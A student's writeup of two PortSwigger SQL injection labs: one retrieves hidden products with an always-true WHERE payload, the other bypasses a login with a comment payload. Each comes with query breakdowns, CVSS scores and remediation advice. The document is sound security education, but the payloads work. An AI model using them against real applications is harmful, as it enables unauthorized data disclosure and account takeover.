# SQL Injection — Technical Writeups

> Topic requirement: at least 14 labs solved, at least 2 technical writeups. The two writeups below cover the two foundational SQLi classes I solved.

![PortSwigger — all required labs solved](../screenshots/all-labs-solved.png)

---

## Writeup 1 — SQL Injection in WHERE clause allowing retrieval of hidden data

**Vulnerability Name:** SQL Injection (in-band, WHERE clause)
**Lab:** SQL injection vulnerability in WHERE clause allowing retrieval of hidden data
**Lab URL:** https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data

### Description
The shop filters products by category. When a category is selected the application builds a SQL query and concatenates the user-supplied `category` value straight into the `WHERE` clause without using a parameterized query. Because the input is treated as part of the SQL code (not just data), it can change what the query does. The backend query looks like:

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

Only released products in that category are meant to be shown. By injecting SQL into the `category` parameter the condition can be forced always-true and the trailing `released = 1` check commented out, so the database returns every product, including unreleased/hidden ones.

### Steps to Exploit
1. Open the lab and click any product category (e.g. "Gifts"). The URL becomes `/filter?category=Gifts`.
2. Edit the `category` parameter in the address bar to inject the payload.
3. Send the request.
4. The page now lists products from **all** categories, including hidden/unreleased ones — the lab is marked solved.

### Proof of Concept
**Payload (in the `category` parameter):**
```
'+OR+1=1--
```
**Final URL:**
```
/filter?category=Gifts'+OR+1=1--
```
**Original query:**
```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```
**Resulting query after injection:**
```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```
The single quote closes the string, `OR 1=1` forces every row to match, and `--` comments out the rest of the query (`AND released = 1`), so unreleased products are revealed.

### Screenshot
![SQLi WHERE clause — hidden data revealed / lab solved](../screenshots/sqli.png)

### Impact
- **Information Disclosure** — attackers can read data the application intended to hide.
- The same injection point can be escalated to dump entire tables (UNION attacks) or extract credentials, so the real-world impact ranges up to full database compromise.

### Recommended Remediation
- Use **parameterized queries / prepared statements** so user input is always treated as data, never as SQL code.
- Apply **server-side input validation** (allow-list of valid category names).
- Apply **least privilege** to the database account so even a successful injection has limited reach.

### CVSS
**CVSS v3.1: 8.6 (High)** — `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N`
Remotely exploitable over the network, no privileges or user interaction, leading to high confidentiality impact (disclosure of hidden data) with a scope change across the data store.

---

## Writeup 2 — SQL Injection vulnerability allowing login bypass

**Vulnerability Name:** SQL Injection (authentication bypass)
**Lab:** SQL injection vulnerability allowing login bypass
**Lab URL:** https://portswigger.net/web-security/sql-injection/lab-login-bypass

### Description
The login form concatenates the submitted `username` into a SQL lookup without parameterization. The query resembles:

```sql
SELECT * FROM users WHERE username = '<username>' AND password = '<password>'
```

By injecting a SQL comment into the username, everything after it — including the password comparison — is commented out, so the database authenticates the attacker as any known user without a valid password.

### Steps to Exploit
1. Submit the login form and observe `POST /login` with `username` and `password` fields.
2. Set the username to `administrator'--` so the query is truncated before the password check.
3. Submit any password value.
4. The application logs in as `administrator` and the lab is marked solved.

### Proof of Concept
**Payload (in the `username` field):**
```
administrator'--
```
**Request body:**
```
csrf=<token>&username=administrator'--&password=x
```
**Original query:**
```sql
SELECT * FROM users WHERE username = 'administrator' AND password = 'x'
```
**Resulting query after injection:**
```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = 'x'
```
The `--` comments out the `AND password = 'x'` comparison, so the row for `administrator` is returned and the session is established as that user.

### Impact
- **Complete authentication bypass** and account takeover of any user, including administrators.
- Leads to full compromise of the application and all data/functions reachable by the impersonated account.

### Recommended Remediation
- Use **parameterized queries** for the login lookup.
- Verify the password hash in application code (never inline in SQL).
- Enforce generic error messages, rate-limiting, and MFA.

### CVSS
**CVSS v3.1: 9.8 (Critical)** — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`
Unauthenticated, network-exploitable authentication bypass yielding full administrative access — maximum confidentiality, integrity and availability impact.
